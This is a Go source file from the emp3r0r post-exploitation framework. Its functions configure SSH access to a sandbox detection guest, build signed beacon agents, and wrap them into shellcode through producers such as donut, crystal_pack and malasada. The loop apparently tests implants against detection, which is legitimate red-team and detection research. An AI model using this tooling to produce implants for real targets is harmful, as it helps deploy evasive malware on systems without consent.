package operator

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"github.com/jm33-m0/emp3r0r/core/internal/cc/api/client"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/builder"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/detection"
	"github.com/jm33-m0/emp3r0r/core/internal/cc/modules"
	"github.com/jm33-m0/emp3r0r/core/internal/live"
)

// guestConfig resolves the debugger's sandbox SSH endpoint. The operator must
// opt in with a flag or the environment; there is no implicit default host.
func (opts detectLoopOptions) guestConfig() (*detection.GuestSSHConfig, error) {
	endpoint := envOr(opts.GuestSSH, "EMP3R0R_DETECTION_GUEST_SSH")
	key := envOr(opts.GuestSSHKey, "EMP3R0R_DETECTION_GUEST_SSH_KEY")
	if endpoint == "" && key == "" {
		return nil, nil
	}
	if endpoint == "" || key == "" {
		return nil, fmt.Errorf("guest SSH requires both --guest-ssh user@host:port and --guest-ssh-key")
	}
	user, host, port, err := detection.ParseGuestSSHEndpoint(endpoint)
	if err != nil {
		return nil, err
	}
	key = detection.ExpandHomePath(key)
	if info, err := os.Stat(key); err != nil || !info.Mode().IsRegular() {
		return nil, fmt.Errorf("guest SSH key %q is not readable", key)
	}
	exclude := envOr(opts.GuestSSHExclude, "EMP3R0R_DETECTION_GUEST_SSH_EXCLUDE")
	return &detection.GuestSSHConfig{
		Platform: opts.Platform, Host: host, Port: port, User: user, KeyPath: key,
		KnownHostsPath: detection.ExpandHomePath(opts.GuestSSHKnownHosts),
		Fingerprint:    strings.TrimSpace(opts.GuestSSHFingerprint),
		Insecure:       opts.GuestSSHInsecure,
		ExcludePath:    exclude,
		Timeout:        opts.GuestSSHTimeout,
	}, nil
}

// parseGuestSSHEndpoint keeps the operator test surface stable; the parser
// itself lives in the detection package so MCP uses the same rules.
func parseGuestSSHEndpoint(value string) (user, host string, port int, err error) {
	return detection.ParseGuestSSHEndpoint(value)
}

func generateAgentShellcode(opts detectLoopOptions, logf func(string, ...any)) (shellcode, agentArtifact, producer, agentType, agentUUID string, err error) {
	plan, err := resolveDetectLoopBeacon(opts)
	if err != nil {
		return "", "", "", "", "", err
	}
	logf("beacon: %s %s/%s from %s", plan.Runtime, plan.Platform, plan.Kind, plan.SourceDir)
	// The builder mutates shared runtime and on-disk config; serialize with
	// the manual generate commands and the model's BuildBeacon tool.
	generationMu.Lock()
	result, err := detection.BuildBeaconArtifact(opts.CC, detection.AgentBuildOptions{
		Type: plan.AgentType(), Runtime: plan.Runtime, Kind: plan.Kind,
		Arch: opts.Arch, Platform: plan.Platform, SourceDir: plan.SourceDir,
		Resolver: opts.AgentResolver, BuildTags: opts.AgentTags,
		Glibc: opts.AgentGlibc, Dynload: opts.AgentDynload, Libc: opts.AgentLibc,
		Spoof: detection.AgentSpoofProvider(plan.Platform, opts.Arch, opts.SMW),
	}, client.SignAgent)
	generationMu.Unlock()
	if err != nil {
		return "", "", "", "", "", err
	}
	if result == nil || strings.TrimSpace(result.ArtifactPath) == "" {
		return "", "", "", "", "", fmt.Errorf("beacon build produced no artifact")
	}

	if plan.Platform == "linux" {
		pic, err := buildMalasadaShellcode(opts, result.ArtifactPath, result.AgentUUID, logf)
		if err != nil {
			return "", "", "", "", "", err
		}
		producer, _ := detection.SoleProducer(opts.Platform)
		return pic, result.ArtifactPath, producer, plan.AgentType(), result.AgentUUID, nil
	}

	if plan.Kind == builder.BeaconKindPICO {
		shellcode := strings.TrimSpace(result.ShellcodePath)
		if shellcode == "" {
			shellcode = result.ArtifactPath
		}
		return shellcode, result.ArtifactPath, "", plan.AgentType(), result.AgentUUID, nil
	}

	producers, err := detection.ParseProducerDirs(opts.Producers)
	if err != nil {
		return "", "", "", "", "", err
	}
	producer, producerDir, agentType := chooseShellcodeProducer(producers, plan.AgentType())
	if producer == "" {
		return "", "", "", "", "", fmt.Errorf("no configured producer accepts beacon type %s (configured: %s); pass --shellcode or add a matching --producer entry",
			plan.AgentType(), strings.Join(detection.ProducerNames(producers), ", "))
	}
	if err := detection.ValidateProducerInput(producer, result.ArtifactPath); err != nil {
		return "", "", "", "", "", err
	}
	logf("agent type: %s; producer: %s", agentType, producer)
	wrap, err := detection.LoadProducer(producers, producer)
	if err != nil {
		return "", "", "", "", "", err
	}
	output := result.ArtifactPath + "." + detection.ProducerShellcodeExt(producerDir)
	flags := wrap.WrapFlags(result.ArtifactPath, output, nil)
	buildLog, err := modules.BuildLocalModuleAt(producerDir, producer, flags)
	if err != nil {
		return "", "", "", "", "", fmt.Errorf("%s producer: %w\n%s", producer, err, lastLogLines(buildLog, 20))
	}
	payloads := detection.ParseGeneratedPayloads(buildLog)
	if len(payloads) == 0 {
		return "", "", "", "", "", fmt.Errorf("%s producer did not report a generated payload", producer)
	}
	return payloads[len(payloads)-1].Path, result.ArtifactPath, producer, agentType, result.AgentUUID, nil
}

// buildMalasadaShellcode runs the installed malasada module on a C agent
// shared object. The module builds from its editable source, so a source edit
// changes the next blob.
func buildMalasadaShellcode(opts detectLoopOptions, soPath, agentUUID string, logf func(string, ...any)) (string, error) {
	producer, dir := detection.SoleProducer(opts.Platform)
	if dir == "" {
		return "", fmt.Errorf("no Linux shellcode producer is installed")
	}
	outDir := filepath.Join(live.EmpWorkSpace, "detection", "shellcode")
	if err := os.MkdirAll(outDir, 0o700); err != nil {
		return "", fmt.Errorf("create shellcode directory: %w", err)
	}
	output := filepath.Join(outDir, producer+"-"+strings.TrimSpace(agentUUID)+".bin")
	logf("%s producer: %s -> %s", producer, soPath, output)
	artifact, buildLog, err := detection.WrapWithProducer(
		map[string]string{producer: dir}, producer, soPath, output, nil)
	if err != nil {
		return "", fmt.Errorf("%s producer: %w\n%s", producer, err, lastLogLines(buildLog, 20))
	}
	return artifact, nil
}

// chooseShellcodeProducer maps an agent type to a producer: donut wraps a
// Windows EXE, crystal_pack wraps a DLL as Crystal Palace PICO and is used when
// that module can link on this host. The producer also fixes the agent type
// because crystal_pack only accepts a DLL.
func chooseShellcodeProducer(producers map[string]string, requested string) (producer, dir, agentType string) {
	kind := "dll"
	agentType = builder.PayloadTypeWindowsDLL
	switch strings.ToLower(strings.TrimSpace(requested)) {
	case builder.PayloadTypeWindowsExecutable:
		kind, agentType = "exe", builder.PayloadTypeWindowsExecutable
	case builder.PayloadTypeWindowsDLL:
		kind, agentType = "dll", builder.PayloadTypeWindowsDLL
	case builder.PayloadTypeLinuxSO:
		kind, agentType = "so", builder.PayloadTypeLinuxSO
	}
	for _, name := range detection.ProducerNames(producers) {
		dir := strings.TrimSpace(producers[name])
		if dir == "" || !detection.ProducerAvailable(dir) || !detection.ProducerAccepts(producers, name, kind) {
			continue
		}
		return name, dir, agentType
	}
	return "", "", ""
}
